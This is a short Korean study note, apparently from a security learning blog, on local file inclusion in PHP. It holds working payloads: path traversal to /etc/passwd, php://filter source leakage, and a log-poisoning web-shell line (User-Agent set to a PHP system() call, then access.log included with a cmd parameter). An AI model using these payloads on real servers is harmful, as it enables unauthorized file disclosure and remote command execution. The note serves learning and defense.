---
title: "[WEB] File inclusion"
date: 2026-12-09 02:08:22 +0900
category: Study
subcategory: WEB
tags: [WEB,LFI]
---

**File Inclusion (LFI)**

웹서버는 파일을 PHP로 실행할지를 확장자로 판단하지만, Include()는 확장자와 무관하게 내용을 PHP로 실행한다.
이것이 LFI의 핵심이다.

**[절대경로 VS 상대경로]**

절대경로는 웹루트 위치를 정확히 알아야 쓰고, 상대경로는 위치를 몰라도 현재 페이지 기준으로 움직 일 수있다.
또 코드가 입력 앞에 경로를 강제로 붙히는 경우, 그 폴더를 ../로 빠져나와야 해서 상대 경로를 사용한다.
```text
절대경로 : 루트(/)부터 파일명까지 전부다 알고 있을 때
ex) ?page=/etc/passwd
상대경로 : 현재 페이지 위치 기준으로 거슬러 올라갈 때
ex) ?page=../../../../../../etc/passwd
```

**[php://filter로 소스 유출]**
일반 LFI는 Include가 PHP를 실행해버려서 실행 결과만 보이고 소스는 보이지 않는다.
php://filter로 Base64인코딩을 하면 <?php 형태가 아닌 글자 덩어리가 돼서 실행되지 않고 그대로 출력된다.
디코딩해 실행 전의 날것 그대로 소스를 얻을 수 있다.
```text
?page=php://filter/convert.base64-encode/resource=example.php
```

**[LFI의 RCE확장]**
1.File Upload 결합 : webshell.php.jpg 처럼 확장자를 우회해 업로드 후 LFI로 include해 실행
2.로그 포이즈닝 : 요청 헤더 User-Agent에 PHP 코드를 넣어 웨서버의 access.log에 기록시키고, 그 로그를 LFI로 Include해 실행
RFI가 꺼져 있어도 외부 URL을 불러오지 않으니 RFI 비활성화와 무관하게 동작한다.
```text
User-Agent: <?php system($_GET['cmd']); ?>
?page=/var/log/apache2/access.log&cmd=id
```